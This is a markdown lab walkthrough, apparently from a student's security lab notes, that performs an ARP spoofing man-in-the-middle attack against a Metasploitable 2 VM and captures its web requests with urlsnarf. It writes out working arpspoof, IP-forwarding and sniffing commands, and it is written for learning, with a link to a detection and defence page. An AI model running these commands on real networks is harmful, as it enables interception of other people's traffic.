# ARP Spoofing
ARP spoofing is a common form of a network attack that is used for a Man-in-the-Middle attack, where network traffic can be intercepted from a user and passed on. 
A lot of the times this can happen without being noticed, unless you have a tool to seek out this type of attack. 
That is what we are going to do here: Scan for and Perform an ARP spoof attack against the MSL2 server. 
## Time to Spoof
1. Open the Kali, pfSense, and MSL2 VMs within VirtualBox.
2. Run the netdiscover command to bring up the IPs for the VMs.
``` 
sudo netdiscover
```
```
 Currently scanning: Finished!   |   Screen View: Unique Hosts              
                                                                            
 255 Captured ARP Req/Rep packets, from 2 hosts.   Total size: 15300        
 _____________________________________________________________________________________
   IP                     At MAC Address           Count  Len   MAC Vendor / Hostname      
 -------------------------------------------------------------------------------------
 <PFSENSE_IP>              <PFSENSE_MAC>           254   15240  PCS Systemtechnik GmbH   
 <MSL2_IP>                 <MSL2_MAC>                1      60  PCS Systemtechnik GmbH 
```
Pressing *CTRL+C* ends the scan. The following command will allow the Kali machine to forward packets on behalf of other machines by enabling IP forwarding:   
``` 
sudo echo 1 > /proc/sys/net/ipv4/ip_forward 
```
3. To perform the ARP spoof, run the following commands in one terminal to generate multiple fake ARP replies:
``` 
sudo -i #Sets the user to root
arpspoof -i eth0 -t <<MSL2_IP> <PFSENSE_IP> #This will run the arpspoof program and traffic will follow 
```
4. Now is to trick the router to believe that our machine is the Metasploitable server. Open another terminal window to run the following command:
``` 
sudo -i #Sets the user to root
arpspoof -i eth0 -t <PFSENSE_IP> <MSL2_IP>  #Swap the positions of the IPs
```
5. Now, packets can be inspected to be used later. Open 1 more terminal window to run the following command:
``` 
sudo -i #Sets the user to root
urlsnarf -i eth0  #Sniffs packets that traveling on eth0
```
To generate network traffic within this terminal, run the following *wget* within the Metasploitable VM: 
``` 
msfadmin@metasploitable:~$ wget http://www.google.com
```
Captures like the following should appear within the **urlsnarf** window: 
``` 
<MSL2> -- "[DATE_AND_TIME -0500] "GET http://www.google.com/ HTTP/"1.0" -- "-" "wget/1.10.2"
```
6. To close out and reset the ARP tables once captured, return to each terminal window within the Kali machine and hit *CTRL+C*.

Once completer, we have a list of traffic that has been intercepted from our MSL2 target VM through an ARP Spoof or a Man-in-the-Middle attack. This whole process can also be put together in a [python script](./arpSpoof.py) to be run automatically when executed, and stopped when you type on your keyboard. 
Now that the spoof has been performed, we can work on [Detecting and Defending](./Detecting-ARP-Spoof.md) against the spoof.
